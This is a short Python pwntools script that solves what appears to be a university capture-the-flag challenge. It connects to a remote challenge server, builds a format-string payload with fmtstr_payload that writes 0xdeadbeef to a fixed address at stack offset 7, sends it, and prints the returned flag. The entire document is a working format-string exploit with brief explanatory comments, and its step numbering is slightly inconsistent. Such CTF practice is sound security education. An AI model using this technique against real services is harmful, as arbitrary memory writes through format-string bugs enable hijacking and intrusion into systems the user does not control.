from pwn import *

def main():
    # 1. Connect to the server
    host = "mustard.stt.rnl.tecnico.ulisboa.pt"
    port = 25196
    p = remote(host, port)

    target_addr = 0x804c044

    # 4. Construct the Payload
    # We want to write 0xdeadbeef into target_addr.
    # 'offset=7' is the stack offset we found in the previous challenges.
    # 'write_size'='byte' tells it to use the split-byte method (hh) we discussed.
    writes = {target_addr: 0xdeadbeef}
    payload = fmtstr_payload(offset=7, writes=writes, write_size='byte')

    # 4. Send the payload
    print(f"Sending payload: {payload}")
    p.sendline(payload)

    # 6. Receive and print the response (the flag)
    # recvall() grabs everything the server sends back until it closes the connection.
    output = p.recvall().decode(errors='ignore')
    print("\n--- Server Output ---")
    print(output)

if __name__ == "__main__":
    main()